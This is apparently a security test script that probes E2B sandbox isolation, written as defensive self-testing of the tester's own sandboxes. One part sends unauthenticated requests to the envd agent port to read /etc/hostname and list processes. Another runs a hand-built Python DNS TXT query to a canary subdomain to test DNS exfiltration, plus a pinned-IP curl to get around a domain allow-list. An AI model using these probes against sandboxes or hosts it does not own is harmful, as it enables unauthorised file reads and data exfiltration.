// (a) Is envd (port 49983) usable by an unauthenticated third party who knows the sandbox ID?
// (b) allowOut domain + dnsServers: [] — can DNS exfil be closed while keeping a domain allow-list?

import { ALL_TRAFFIC } from "e2b";
import { createSbx, killSbx, sh, writeRaw } from "./lib.mjs";

const out = {};
export default async function () {
	const a = await createSbx("exp8-envd-unauth", {
		timeoutMs: 60_000,
		network: { allowPublicTraffic: false },
	});
	try {
		const base = `https://49983-${a.sandboxId}.e2b.app`;
		const f = async (p, init) =>
			fetch(base + p, init).then(
				async r => ({ status: r.status, body: (await r.text()).slice(0, 80) }),
				e => ({ err: e.message }),
			);
		out.envdUnauth = {
			health: await f("/health"),
			filesRead: await f("/files?path=/etc/hostname"),
			processList: await f("/process.Process/List", {
				method: "POST",
				headers: { "content-type": "application/json", "connect-protocol-version": "1" },
				body: "{}",
			}),
			processListWithBasicOnly: await f("/process.Process/List", {
				method: "POST",
				headers: {
					"content-type": "application/json",
					"connect-protocol-version": "1",
					authorization: "Basic dXNlcjo=",
				},
				body: "{}",
			}),
		};
		console.log("envdUnauth", JSON.stringify(out.envdUnauth));
	} finally {
		await killSbx(a, "exp8-envd-unauth");
	}
	const b = await createSbx("exp8-dnsServers-empty", {
		timeoutMs: 90_000,
		network: { denyOut: [ALL_TRAFFIC], allowOut: ["httpbin.org"], dnsServers: [] },
	});
	try {
		const info = await b.getInfo();
		const r = await sh(
			b,
			`curl -sS -m5 -o /dev/null -w '%{http_code}\\n' https://httpbin.org/get 2>&1 | tail -1; echo ---; python3 - <<'PY'
import socket,struct,random
def q(server,name):
    tid=random.randint(0,65535); m=struct.pack(">HHHHHH",tid,0x100,1,0,0,0)
    for p in name.split("."): m+=bytes([len(p)])+p.encode()
    m+=b"\\0"+struct.pack(">HH",16,1)
    s=socket.socket(socket.AF_INET,socket.SOCK_DGRAM); s.settimeout(3)
    try:
        s.sendto(m,(server,53)); s.recvfrom(512); return "answered"
    except Exception as e: return type(e).__name__
print("dns 8.8.8.8 TXT unique:", q("8.8.8.8","u1x9k2.exfil-canary.example.com"))
print("dns 1.1.1.1 TXT unique:", q("1.1.1.1","u1x9k2.exfil-canary.example.com"))
PY
curl -sS -m5 -o /dev/null -w 'httpbin_by_pinned_ip_sni %{http_code}\\n' --resolve httpbin.org:443:3.221.253.123 https://httpbin.org/get 2>&1 | tail -1`,
			{ timeoutMs: 60_000 },
		);
		out.dnsServersEmpty = {
			requested: { denyOut: [ALL_TRAFFIC], allowOut: ["httpbin.org"], dnsServers: [] },
			observedNetwork: info.network ?? null,
			probe: r.stdout.trim() + (r.error ? ` ERR ${r.error}` : ""),
		};
		console.log("dnsServersEmpty", JSON.stringify(out.dnsServersEmpty));
	} finally {
		await killSbx(b, "exp8-dnsServers-empty");
	}
	writeRaw("exp8-envd-dns.json", out);
}
